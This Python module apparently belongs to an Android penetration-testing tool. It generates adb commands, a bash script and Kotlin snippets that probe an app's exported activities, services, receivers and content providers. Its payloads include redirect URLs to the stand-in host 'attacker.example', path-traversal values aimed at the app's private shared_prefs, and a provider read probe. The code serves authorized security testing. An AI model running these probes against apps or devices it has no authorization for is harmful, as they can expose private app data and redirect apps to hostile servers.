"""Generate ready-to-run adb commands and attacker-app snippets for exported components.

Extras, deep-link query parameters and provider paths are recovered from the decompiled code of each
component, so the commands reach real code paths instead of only launching the component.
"""

from __future__ import annotations

import re
import shlex
from pathlib import Path

from d3x_core.domain.entities import AppPackage, Component, ComponentType
from d3x_core.domain.poc import ComponentPoc, IntentExtra, PocCommand
from d3x_core.services.security_scanner import is_strong_permission

MAX_PER_KIND = 3
MAX_EXTRAS = 12
MAX_SOURCE_BYTES = 2_000_000

_VIEW = "android.intent.action.VIEW"
_BROWSABLE = "android.intent.category.BROWSABLE"
_IGNORED_ACTIONS = {"android.intent.action.MAIN", _VIEW}

_EXTRA_GETTER = re.compile(
    r"\.get(String|Int|Boolean|Long|Float|Parcelable|Serializable|StringArrayList|Bundle)Extra\(\s*\"([^\"]{1,80})\""
)
_BUNDLE_GETTER = re.compile(
    r"\b(?:getExtras\(\)|extras|bundle|arguments)\.get(String|Int|Boolean|Long|Float)\(\s*\"([^\"]{1,80})\""
)
_QUERY_PARAM = re.compile(r"\.getQueryParameter\(\s*\"([^\"]{1,80})\"")
_URI_MATCHER = re.compile(r"\.addURI\(\s*\"[^\"]*\"\s*,\s*\"([^\"]{0,120})\"")

_TYPE = {
    "String": "string",
    "Int": "int",
    "Boolean": "bool",
    "Long": "long",
    "Float": "float",
    "StringArrayList": "string_list",
    "Parcelable": "parcelable",
    "Serializable": "serializable",
    "Bundle": "bundle",
}
# `am` flags per extra type; the rest can only be sent from an app.
_AM_FLAG = {"string": "--es", "int": "--ei", "bool": "--ez", "long": "--el", "float": "--ef", "string_list": "--esal"}
_KOTLIN_VALUE = {"int": "1", "bool": "true", "long": "1L", "float": "1f"}

_URL_KEY = re.compile(r"url|uri|link|redirect|next|target|callback|href|web", re.I)
_PATH_KEY = re.compile(r"path|file|dir|folder", re.I)
# Flags that only close or reset the screen: listed, but not sent by default.
_TEARDOWN_KEY = re.compile(r"exit|finish|close|kill|logout|quit", re.I)


def _payload(key: str, kind: str, package: str) -> str | None:
    if _TEARDOWN_KEY.search(key):
        return None
    if kind == "int" or kind == "long":
        return "1"
    if kind == "float":
        return "1.0"
    if kind == "bool":
        return "true"
    if kind not in ("string", "string_list", "query"):
        return None
    if _URL_KEY.search(key):
        return "https://attacker.example/d3x"
    if _PATH_KEY.search(key):
        return f"../../../../data/data/{package}/shared_prefs/"
    return "d3x"


def _read(path: Path) -> str:
    try:
        if path.stat().st_size > MAX_SOURCE_BYTES:
            return ""
        return path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return ""


def _component_source(sources_dir: Path | None, comp: Component) -> str:
    if sources_dir is None:
        return ""
    texts = []
    for cls in dict.fromkeys(c for c in (comp.name, comp.target_activity) if c):
        texts.append(_read(sources_dir / (cls.split("$", 1)[0].replace(".", "/") + ".java")))
    return "\n".join(texts)


def extract_extras(source: str, package: str) -> list[IntentExtra]:
    found: dict[str, IntentExtra] = {}
    for rx in (_EXTRA_GETTER, _BUNDLE_GETTER):
        for m in rx.finditer(source):
            kind = _TYPE[m.group(1)]
            found.setdefault(
                m.group(2), IntentExtra(key=m.group(2), type=kind, value=_payload(m.group(2), kind, package))
            )
    for m in _QUERY_PARAM.finditer(source):
        key = m.group(1)
        found.setdefault(f"?{key}", IntentExtra(key=key, type="query", value=_payload(key, "query", package)))
    return list(found.values())[:MAX_EXTRAS]


def _concrete_path(pattern: str) -> str:
    """Turn a path / pathPrefix / pathPattern into one path that matches it."""
    path = pattern.replace("\\\\.", ".").replace("\\.", ".")
    path = re.sub(r"(?:\.\*)+$", "", path)  # trailing wildcard: the prefix alone matches
    path = path.replace(".*", "d3x")
    path = re.sub(r"[\\^$*+?()\[\]{}|]", "", path)
    return path if path.startswith("/") else "/" + path


def _example_uris(comp: Component) -> list[str]:
    out: list[str] = []
    for f in comp.intent_filters:
        if not f.is_deep_link:
            continue
        for scheme in f.schemes:
            if scheme in ("file", "content"):
                continue
            for host in f.hosts or ("",):
                # Any host is accepted, so the PoC points the app at a server the tester controls.
                host = "attacker.example" if host in ("*", "") else host
                host = host.replace("*.", "")
                for path in f.paths or ("",):
                    uri = f"{scheme}://{host}{_concrete_path(path) if path else ''}"
                    if uri not in out:
                        out.append(uri)
    return out


def _with_query(uri: str, extras: list[IntentExtra]) -> str:
    params = [f"{e.key}={e.value}" for e in extras if e.type == "query" and e.value]
    if not params:
        return uri
    return uri + ("&" if "?" in uri else "?") + "&".join(params)


_DOUBLE_QUOTE_UNSAFE = re.compile(r'["$`\\!]')
_CONTROL = re.compile(r"[\x00-\x1f\x7f]+")


def _adb(args: list[str]) -> str:
    """`adb shell` re-parses its argument on the device, so quote once for the device and once for the host."""
    # No real component, action or URI contains control characters; hostile ones would split the line.
    args = [_CONTROL.sub(" ", a) for a in args]
    device = shlex.join(args)
    if device == " ".join(args):
        return f"adb shell {device}"
    if not _DOUBLE_QUOTE_UNSAFE.search(device):
        return f'adb shell "{device}"'
    return "adb shell " + shlex.quote(device)


def _extra_args(extras: list[IntentExtra]) -> list[str]:
    args: list[str] = []
    for e in extras:
        flag = _AM_FLAG.get(e.type)
        if flag and e.value is not None:
            args += [flag, e.key, e.value]
    return args


def _kt(text: str) -> str:
    """Kotlin string literal content; also flattens control characters from hostile manifests."""
    escaped = text.replace("\\", "\\\\").replace('"', '\\"').replace("$", "\\$")
    return _CONTROL.sub(" ", escaped)


def _kotlin(comp: Component, package: str, extras: list[IntentExtra], action: str | None, uri: str | None) -> str:
    if comp.type is ComponentType.PROVIDER:
        authority = comp.authorities[0] if comp.authorities else package
        return (
            f'val uri = Uri.parse("content://{_kt(authority)}/")\n'
            "contentResolver.query(uri, null, null, null, null)?.use { c ->\n"
            "    while (c.moveToNext()) {\n"
            '        Log.d("d3x", (0 until c.columnCount).joinToString { c.getString(it) ?: "null" })\n'
            "    }\n"
            "}"
        )
    lines = ["val intent = Intent().apply {", f'    setClassName("{_kt(package)}", "{_kt(comp.name)}")']
    if action:
        lines.append(f'    action = "{_kt(action)}"')
    if uri:
        lines.append(f'    data = Uri.parse("{_kt(uri)}")')
    for e in extras:
        if e.type == "query":
            continue
        if e.type in ("parcelable", "serializable", "bundle"):
            note = "nested Intent? try intent redirection" if e.type == "parcelable" else "attacker-controlled object"
            lines.append(f'    // putExtra("{_kt(e.key)}", ...)  {e.type}: {note}')
            continue
        if e.value is None:
            lines.append(f'    // putExtra("{_kt(e.key)}", ...)  not sent by default')
            continue
        if e.type == "string_list":
            lines.append(f'    putStringArrayListExtra("{_kt(e.key)}", arrayListOf("{_kt(e.value)}"))')
            continue
        value = _KOTLIN_VALUE.get(e.type, f'"{_kt(e.value)}"')
        lines.append(f'    putExtra("{_kt(e.key)}", {value})')
    lines.append("}")
    call = {
        ComponentType.SERVICE: "startService(intent)",
        ComponentType.RECEIVER: "sendBroadcast(intent)",
    }.get(comp.type, "startActivity(intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))")
    lines.append(call)
    return "\n".join(lines)


def build_component_poc(comp: Component, package: AppPackage, source: str = "") -> ComponentPoc:
    pkg = package.package_name
    target = f"{pkg}/{comp.name}"
    extras = extract_extras(source, pkg) if source else []
    extra_args = _extra_args(extras)
    actions = [a for a in comp.actions if a not in _IGNORED_ACTIONS][:MAX_PER_KIND]
    commands: list[PocCommand] = []
    notes: list[str] = []
    uri_for_kotlin: str | None = None
    optional_actions: list[str | None] = [*actions] or [None]

    if comp.type in (ComponentType.ACTIVITY, ComponentType.ACTIVITY_ALIAS):
        commands.append(PocCommand(label="Launch directly", command=_adb(["am", "start", "-n", target, *extra_args])))
        for uri in _example_uris(comp)[:MAX_PER_KIND]:
            uri = _with_query(uri, extras)
            uri_for_kotlin = uri_for_kotlin or uri
            commands.append(
                PocCommand(
                    label=f"Deep link {uri.split('?', 1)[0]}",
                    # No extras: this is what a link in a browser or another app can send.
                    command=_adb(["am", "start", "-W", "-a", _VIEW, "-c", _BROWSABLE, "-d", uri]),
                )
            )
        for action in actions:
            commands.append(
                PocCommand(
                    label=f"Action {action}", command=_adb(["am", "start", "-a", action, "-n", target, *extra_args])
                )
            )
    elif comp.type is ComponentType.SERVICE:
        for act in optional_actions:
            args = ["am", "start-service", "-n", target, *(["-a", act] if act else []), *extra_args]
            commands.append(PocCommand(label=f"Start service{f' ({act})' if act else ''}", command=_adb(args)))
        notes.append("Android 8+ may refuse background starts; use `am start-foreground-service` if so.")
        if "onBind" in source:
            notes.append("Implements onBind: the bound (AIDL/Messenger) interface needs an attacker app.")
    elif comp.type is ComponentType.RECEIVER:
        for act in optional_actions:
            args = ["am", "broadcast", "-n", target, *(["-a", act] if act else []), *extra_args]
            commands.append(PocCommand(label=f"Broadcast{f' {act}' if act else ''}", command=_adb(args)))
    elif comp.type is ComponentType.PROVIDER:
        paths = list(
            dict.fromkeys(m.group(1).replace("#", "1").replace("*", "d3x") for m in _URI_MATCHER.finditer(source))
        )
        for authority in comp.authorities[:MAX_PER_KIND]:
            base = f"content://{authority}"
            commands.append(PocCommand(label=f"Query {base}/", command=_adb(["content", "query", "--uri", f"{base}/"])))
            for path in paths[: MAX_PER_KIND + 2]:
                uri = f"{base}/{path.lstrip('/')}"
                commands.append(PocCommand(label=f"Query {uri}", command=_adb(["content", "query", "--uri", uri])))
            if comp.grant_uri_permissions or "FileProvider" in comp.name or "openFile" in source:
                uri = f"{base}/..%2F..%2Fshared_prefs%2F"
                commands.append(
                    PocCommand(label="Path traversal probe", command=_adb(["content", "read", "--uri", uri]))
                )
        if "openFile" in source:
            notes.append("Overrides openFile: check that the resolved path stays inside the intended directory.")

    for e in extras:
        if e.key == "android.intent.extra.STREAM":
            notes.append(
                "Reads EXTRA_STREAM: from an app, share a file:// or content:// URI that points at this app's own "
                "private files and check whether it copies, uploads or displays them."
            )
        elif e.type == "parcelable":
            notes.append(f"Reads Parcelable extra '{e.key}': if it is an Intent, test intent redirection from an app.")
        elif e.type in ("serializable", "bundle"):
            notes.append(f"Reads {e.type} extra '{e.key}': only an app can send it.")
    guarded = is_strong_permission(comp.permission, package)
    if comp.permission:
        notes.insert(
            0,
            f"Guarded by {comp.permission}"
            + (" (signature-level: other apps cannot call it)." if guarded else " (obtainable by other apps)."),
        )
    return ComponentPoc(
        component=comp.name,
        type=comp.type,
        permission=comp.permission,
        guarded=guarded,
        extras=extras,
        commands=commands,
        kotlin=_kotlin(comp, pkg, extras, actions[0] if actions else None, uri_for_kotlin),
        notes=notes,
    )


def build_pocs(package: AppPackage, sources_dir: Path | None) -> list[ComponentPoc]:
    pocs = [
        build_component_poc(c, package, _component_source(sources_dir, c))
        for c in package.exported_components
        if c.enabled
    ]
    # Unguarded components first: that is where an attacker starts.
    return sorted(pocs, key=lambda p: (p.guarded, p.type.value, p.component))


def _comment(text: str) -> str:
    """Manifest strings are attacker-controlled: a newline in a comment would start a new shell command."""
    return "# " + _CONTROL.sub(" ", text)


def poc_script(package: AppPackage, pocs: list[ComponentPoc]) -> str:
    lines = [
        "#!/usr/bin/env bash",
        _comment(f"d3x PoC commands for {package.package_name} {package.version_name or ''}".rstrip()),
        "# Run against a test device or emulator with the app installed. Only test apps you are authorized to test.",
        "set -u",
        "",
    ]
    for poc in pocs:
        lines.append(_comment(f"--- {poc.type.value}: {poc.component}"))
        lines += [_comment(note) for note in poc.notes]
        for cmd in poc.commands:
            lines.append(_comment(cmd.label))
            lines.append(cmd.command)
        lines.append("")
    return "\n".join(lines)
